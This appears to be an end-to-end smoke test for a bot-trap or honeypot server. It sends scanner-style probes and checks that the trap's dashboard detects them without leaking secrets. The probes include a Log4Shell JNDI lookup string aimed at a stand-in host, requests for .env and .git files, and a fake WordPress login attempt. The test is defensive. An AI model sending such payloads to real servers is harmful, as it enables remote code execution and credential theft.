// Sends a handful of bot-like requests to a running trap and checks the dashboard API.
// Usage: node e2e/smoke.mjs <base-url> [dashboard-path]
const base = process.argv[2] || "http://127.0.0.1:8787";
const dash = process.argv[3] ?? "/_dashboard";
const SECRET = "Smoke-Test-Password-913";

async function send(path, init = {}) {
  const res = await fetch(base + path, { redirect: "manual", ...init, headers: { "user-agent": "Mozilla/5.0 zgrab/0.x", ...(init.headers || {}) } });
  await res.arrayBuffer();
  return res;
}

const env = await send("/.env");
if (env.status !== 200 || env.headers.get("x-robots-tag")?.includes("noindex") !== true) throw new Error("fake .env not served");
await send("/.git/config");
await send("/", { headers: { "user-agent": "${jndi:ldap://192.0.2.1/a}" } });
await send("/wp-login.php", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `log=admin&pwd=${SECRET}` });
await send("/robots.txt", { headers: { "user-agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)" } });

// Writes happen after the response, give them a moment.
let stats;
for (let i = 0; i < 20; i++) {
  await new Promise((r) => setTimeout(r, 500));
  stats = await (await fetch(`${base}${dash}/api/stats`)).json();
  if (stats.totals.requests >= 5) break;
}
const live = await (await fetch(`${base}${dash}/api/live`)).json();
const html = await (await fetch(`${base}${dash}/`)).text();

const problems = [];
if (stats.totals.requests < 5) problems.push(`expected 5 requests, got ${stats.totals.requests}`);
if (!stats.attacks.some((a) => a.tag === "log4shell")) problems.push("Log4Shell attempt not detected");
if (!stats.categories.some((c) => c.category === "credential_stuffer")) problems.push("login attempt not classified");
if (!stats.firstBot) problems.push("no first bot");
if (live.events.length < 5) problems.push("live feed is short");
const pub = JSON.stringify(stats) + JSON.stringify(live);
if (pub.includes(SECRET)) problems.push("password leaked into the public API");
if (/\b127\.0\.0\.1\b|\b172\.1[6-9]\.|::1\b/.test(pub)) problems.push("client address leaked into the public API");
if (!html.includes('id="timeline"')) problems.push("dashboard page not served");
if (problems.length) {
  console.error(problems.join("\n"));
  process.exit(1);
}
console.log(`smoke OK: ${stats.totals.requests} requests, ${stats.totals.bots} bots, categories: ${stats.categories.map((c) => c.category).join(", ")}`);
